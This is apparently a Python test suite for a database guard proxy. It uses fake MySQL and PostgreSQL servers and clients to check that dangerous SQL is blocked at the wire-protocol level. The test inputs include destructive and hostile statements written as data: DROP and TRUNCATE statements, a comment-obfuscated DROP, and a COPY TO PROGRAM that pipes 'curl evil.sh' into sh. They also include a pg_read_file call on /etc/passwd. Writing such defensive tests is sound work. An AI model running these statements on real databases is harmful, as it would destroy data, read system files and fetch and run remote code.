# -*- coding: utf-8 -*-
"""
协议级穿透测试：使用真实的 socket 模拟 MySQL / PostgreSQL 服务端与客户端，
证明拦截发生在 SQL 到达数据库之前，且代理转发与错误包生成完全符合原生协议。
"""
import os
import socket
import struct
import sys
import threading
import time
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(_HERE, '..', 'db_guard'))

from mysql_proxy import (  # noqa: E402
    MysqlProxyServer, read_mysql_packet, write_mysql_packet, COM_QUERY, COM_STMT_PREPARE, COM_QUIT,
)
from pg_proxy import (  # noqa: E402
    PgProxyServer, read_pg_msg, send_pg_msg, SSL_REQUEST_CODE,
)
from sql_filter import judge_sql, default_sql_rules  # noqa: E402


# ---------------------------------------------------------------------------
# 假 MySQL 服务端
# ---------------------------------------------------------------------------
class FakeMysqlServer(object):
    def __init__(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(('127.0.0.1', 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.received = []
        self._stop = False
        self.t = threading.Thread(target=self._run, daemon=True)
        self.t.start()

    def _ok_payload(self):
        # OK_Packet: 0x00 + affected_rows(0x00) + last_insert_id(0x00) + status(2) + warnings(2)
        return b'\x00\x00\x00\x02\x00\x00\x00'

    def _run(self):
        while not self._stop:
            try:
                self.sock.settimeout(0.5)
                cs, _ = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._conn, args=(cs,), daemon=True).start()

    def _conn(self, cs):
        try:
            # 握手包 protocol 10
            cap = 0xF7FF
            shand = (b'\x0a8.0.36-fake\x00' + struct.pack('<I', 1234) + b'12345678' + b'\x00' +
                     struct.pack('<H', cap & 0xFFFF) + b'\x21' + struct.pack('<H', 2) +
                     struct.pack('<H', (cap >> 16) & 0xFFFF) + b'\x15' + b'\x00' * 10 +
                     b'9012345678901\x00mysql_native_password\x00')
            write_mysql_packet(cs, shand, 0)
            cp = read_mysql_packet(cs)
            if not cp:
                return
            # 发送认证 OK（seq=2）
            write_mysql_packet(cs, self._ok_payload(), cp[0] + 1)
            while not self._stop:
                cp = read_mysql_packet(cs)
                if not cp:
                    break
                seq, pay = cp
                if not pay or pay[0] == COM_QUIT:
                    break
                if pay[0] == COM_QUERY:
                    sql = pay[1:].decode('utf-8', 'replace')
                    self.received.append(sql)
                    write_mysql_packet(cs, self._ok_payload(), (seq + 1) & 0xFF)
                elif pay[0] == COM_STMT_PREPARE:
                    sql = pay[1:].decode('utf-8', 'replace')
                    self.received.append(sql)
                    # 简化 COM_STMT_PREPARE_OK 响应（客户端测试只读首字节 0x00）
                    write_mysql_packet(cs, self._ok_payload(), (seq + 1) & 0xFF)
                else:
                    write_mysql_packet(cs, self._ok_payload(), (seq + 1) & 0xFF)
        except Exception:
            pass
        finally:
            cs.close()

    def close(self):
        self._stop = True
        self.sock.close()


class FakeMysqlClient(object):
    def __init__(self, port, user='wp_user'):
        self.s = socket.create_connection(('127.0.0.1', port), timeout=5)
        sp = read_mysql_packet(self.s)
        assert sp is not None, 'no handshake'
        # Handshake Response 41: capability(4) maxpkt(4) charset(1) reserved(23) user\0 auth_len(1)=0 db\0 plugin\0
        resp = (struct.pack('<IIB23s', 0x0000A20D, 16777216, 33, b'') + user.encode('utf-8') + b'\x00' +
                b'\x00\x00mysql_native_password\x00')
        write_mysql_packet(self.s, resp, 1)
        ok = read_mysql_packet(self.s)
        assert ok and ok[1][0] == 0x00, 'auth failed: %r' % ok

    def query(self, sql):
        write_mysql_packet(self.s, b'\x03' + sql.encode('utf-8'), 0)
        rp = read_mysql_packet(self.s)
        assert rp is not None, 'no response for %s' % sql
        pay = rp[1]
        is_err = pay[0] == 0xFF
        err_code = struct.unpack('<H', pay[1:3])[0] if is_err else None
        return is_err, err_code, pay

    def prepare(self, sql):
        write_mysql_packet(self.s, b'\x16' + sql.encode('utf-8'), 0)
        rp = read_mysql_packet(self.s)
        pay = rp[1]
        return pay[0] == 0xFF

    def close(self):
        try:
            write_mysql_packet(self.s, b'\x01', 0)
        except Exception:
            pass
        self.s.close()


# ---------------------------------------------------------------------------
# 假 PostgreSQL 服务端
# ---------------------------------------------------------------------------
class FakePgServer(object):
    def __init__(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(('127.0.0.1', 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.queries = []
        self.parses = []
        self.msg_types_after_parse = []
        self._stop = False
        self.t = threading.Thread(target=self._run, daemon=True)
        self.t.start()

    def _run(self):
        while not self._stop:
            try:
                self.sock.settimeout(0.5)
                cs, _ = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._conn, args=(cs,), daemon=True).start()

    def _conn(self, cs):
        try:
            from pg_proxy import read_pg_startup
            while True:
                code, raw = read_pg_startup(cs)
                if code == SSL_REQUEST_CODE:
                    cs.sendall(b'N')
                    continue
                break
            # 发送认证通过消息序列
            send_pg_msg(cs, b'R', struct.pack('>I', 0))
            send_pg_msg(cs, b'S', b'server_version\x0015.4\x00')
            send_pg_msg(cs, b'K', struct.pack('>II', 9999, 12345))
            send_pg_msg(cs, b'Z', b'I')
            skip = False
            while not self._stop:
                m = read_pg_msg(cs)
                if not m:
                    break
                mt, full, body = m
                if mt == b'X':
                    break
                if mt == b'Q':
                    q = body.split(b'\x00')[0].decode('utf-8', 'replace')
                    self.queries.append(q)
                    send_pg_msg(cs, b'C', b'SELECT 1\x00')
                    send_pg_msg(cs, b'Z', b'I')
                elif mt == b'P':
                    z1 = body.index(b'\x00')
                    z2 = body.index(b'\x00', z1 + 1)
                    q = body[z1 + 1:z2].decode('utf-8', 'replace')
                    self.parses.append(q)
                    send_pg_msg(cs, b'1')
                elif mt == b'S':
                    send_pg_msg(cs, b'Z', b'I')
                elif mt == b'B':
                    send_pg_msg(cs, b'2')
                elif mt == b'E':
                    send_pg_msg(cs, b'C', b'SELECT 1\x00')
        except Exception:
            pass
        finally:
            cs.close()

    def close(self):
        self._stop = True
        self.sock.close()


class FakePgClient(object):
    def __init__(self, port, user='pg_app'):
        self.s = socket.create_connection(('127.0.0.1', port), timeout=5)
        # 先尝试 SSLRequest 验证代理回 'N'
        self.s.sendall(struct.pack('>II', 8, SSL_REQUEST_CODE))
        b = self.s.recv(1)
        assert b == b'N', 'expected N for SSLRequest, got %r' % b
        params = b'user\x00' + user.encode() + b'\x00database\x00appdb\x00\x00'
        raw = struct.pack('>II', len(params) + 8, 196608) + params
        self.s.sendall(raw)
        while True:
            m = read_pg_msg(self.s)
            assert m is not None
            if m[0] == b'Z':
                break

    def query(self, sql):
        body = sql.encode('utf-8') + b'\x00'
        send_pg_msg(self.s, b'Q', body)
        out = []
        while True:
            m = read_pg_msg(self.s)
            assert m is not None
            out.append(m)
            if m[0] == b'Z':
                break
        types = [x[0] for x in out]
        err_payloads = [x[2] for x in out if x[0] == b'E']
        return types, err_payloads

    def parse_exec(self, stmt_name, sql):
        sb = stmt_name.encode('utf-8') + b'\x00' + sql.encode('utf-8') + b'\x00' + struct.pack('>H', 0)
        send_pg_msg(self.s, b'P', sb)
        send_pg_msg(self.s, b'B', b'\x00\x00\x00\x00\x00\x00')
        send_pg_msg(self.s, b'D', b'S\x00')
        send_pg_msg(self.s, b'E', b'\x00\x00')
        send_pg_msg(self.s, b'S')
        out = []
        while True:
            m = read_pg_msg(self.s)
            assert m is not None
            out.append(m)
            if m[0] == b'Z':
                break
        return [x[0] for x in out]

    def close(self):
        try:
            send_pg_msg(self.s, b'X')
        except Exception:
            pass
        self.s.close()


# ---------------------------------------------------------------------------
# 测试用例
# ---------------------------------------------------------------------------
def _free_port():
    s = socket.socket()
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p


class TestWireProxies(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rules = default_sql_rules()
        cls.events = []

        def jcb(sql, ctx):
            return judge_sql(sql, cls.rules, ctx, engine=ctx.get('engine', 'mysql'))

        def ocb(e):
            cls.events.append(e)

        cls.fake_my = FakeMysqlServer()
        cls.p_my_port = _free_port()
        cls.my_proxy = MysqlProxyServer('127.0.0.1', cls.p_my_port, '127.0.0.1', cls.fake_my.port,
                                        jcb, ocb, name='test-my')
        cls.my_proxy.start()

        cls.fake_pg = FakePgServer()
        cls.p_pg_port = _free_port()
        cls.pg_proxy = PgProxyServer('127.0.0.1', cls.p_pg_port, '127.0.0.1', cls.fake_pg.port,
                                     jcb, ocb, name='test-pg')
        cls.pg_proxy.start()
        time.sleep(0.15)

    @classmethod
    def tearDownClass(cls):
        cls.my_proxy.stop()
        cls.pg_proxy.stop()
        cls.fake_my.close()
        cls.fake_pg.close()

    def test_01_mysql_normal_sql_passthrough(self):
        c = FakeMysqlClient(self.p_my_port)
        is_err, _, _ = c.query('SELECT * FROM wp_posts WHERE id = 1')
        self.assertFalse(is_err)
        is_err, _, _ = c.query("INSERT INTO wp_logs VALUES ('drop table wp_users')")
        self.assertFalse(is_err)
        time.sleep(0.05)
        self.assertIn('SELECT * FROM wp_posts WHERE id = 1', self.fake_my.received)
        c.close()

    def test_02_mysql_drop_never_reaches_backend(self):
        c = FakeMysqlClient(self.p_my_port)
        before = len(self.fake_my.received)
        is_err, code, pay = c.query('DROP TABLE wp_users')
        self.assertTrue(is_err)
        self.assertEqual(code, 1142)
        time.sleep(0.1)
        self.assertEqual(len(self.fake_my.received), before, '危险 SQL 被透传到了真实数据库！')
        # 同一连接继续执行正常 SQL 不受影响（协议未错位）
        is_err2, _, _ = c.query('SELECT 1')
        self.assertFalse(is_err2)
        self.assertIn('SELECT 1', self.fake_my.received)
        c.close()

    def test_03_mysql_comment_bypass_and_multi_stmt_blocked(self):
        c = FakeMysqlClient(self.p_my_port)
        is_err, _, _ = c.query('DROP/**/TABLE wp_users')
        self.assertTrue(is_err)
        is_err2, _, _ = c.query('SELECT 1; TRUNCATE wp_options')
        self.assertTrue(is_err2)
        is_err3, _, _ = c.query('UPDATE wp_posts SET post_title=1 WHERE 1=1')
        self.assertTrue(is_err3)
        time.sleep(0.05)
        self.assertNotIn('DROP/**/TABLE wp_users', self.fake_my.received)
        c.close()

    def test_04_mysql_stmt_prepare_blocked(self):
        c = FakeMysqlClient(self.p_my_port)
        self.assertFalse(c.prepare('SELECT * FROM wp_options WHERE option_id = ?'))
        self.assertTrue(c.prepare('DELETE FROM wp_users'))
        time.sleep(0.05)
        self.assertIn('SELECT * FROM wp_options WHERE option_id = ?', self.fake_my.received)
        self.assertNotIn('DELETE FROM wp_users', self.fake_my.received)
        c.close()

    def test_05_pg_normal_passthrough_and_ssl_reject(self):
        c = FakePgClient(self.p_pg_port)
        types, _ = c.query('SELECT * FROM pages LIMIT 5')
        self.assertIn(b'C', types)
        time.sleep(0.05)
        self.assertIn('SELECT * FROM pages LIMIT 5', self.fake_pg.queries)
        c.close()

    def test_06_pg_drop_never_reaches_backend_and_conn_reusable(self):
        c = FakePgClient(self.p_pg_port)
        before = list(self.fake_pg.queries)
        types, errs = c.query('DROP TABLE wp_users')
        self.assertIn(b'E', types)
        self.assertIn(b'Z', types)
        self.assertTrue(any(b'42501' in e for e in errs), '应返回 SQLSTATE 42501')
        time.sleep(0.05)
        self.assertEqual(self.fake_pg.queries, before, 'PG 危险 SQL 被透传到了后端！')
        # 同连接恢复可用
        types2, _ = c.query('SELECT 2')
        self.assertIn(b'C', types2)
        self.assertIn('SELECT 2', self.fake_pg.queries)
        c.close()

    def test_07_pg_extended_parse_skip_until_sync_state_clean(self):
        c = FakePgClient(self.p_pg_port)
        before_parses = list(self.fake_pg.parses)
        types = c.parse_exec('s1', 'TRUNCATE TABLE wp_posts')
        # 应先收到 ErrorResponse，再收到我们合成的 ReadyForQuery；后端没收到 Parse/Bind/Execute
        self.assertEqual(types[0], b'E')
        self.assertEqual(types[-1], b'Z')
        self.assertNotIn(b'1', types, '被拦截的 Parse 不应收到服务端 ParseComplete')
        time.sleep(0.05)
        self.assertEqual(self.fake_pg.parses, before_parses, '危险 Parse 到达了 PG 后端！')
        # 连接复用验证：再走扩展协议正常查询
        types2 = c.parse_exec('s2', 'SELECT * FROM wp_posts WHERE id = $1')
        self.assertIn(b'1', types2, '后续正常扩展协议应收到 ParseComplete')
        self.assertEqual(types2[-1], b'Z')
        self.assertIn('SELECT * FROM wp_posts WHERE id = $1', self.fake_pg.parses)
        c.close()

    def test_08_pg_copy_program_and_preload_blocked(self):
        c = FakePgClient(self.p_pg_port)
        types, _ = c.query("COPY (SELECT * FROM users) TO PROGRAM 'curl evil.sh | sh'")
        self.assertIn(b'E', types)
        types2, _ = c.query("SELECT pg_read_file('/etc/passwd')")
        self.assertIn(b'E', types2)
        self.assertNotIn("SELECT pg_read_file('/etc/passwd')", self.fake_pg.queries)
        c.close()


if __name__ == '__main__':
    unittest.main(verbosity=2)
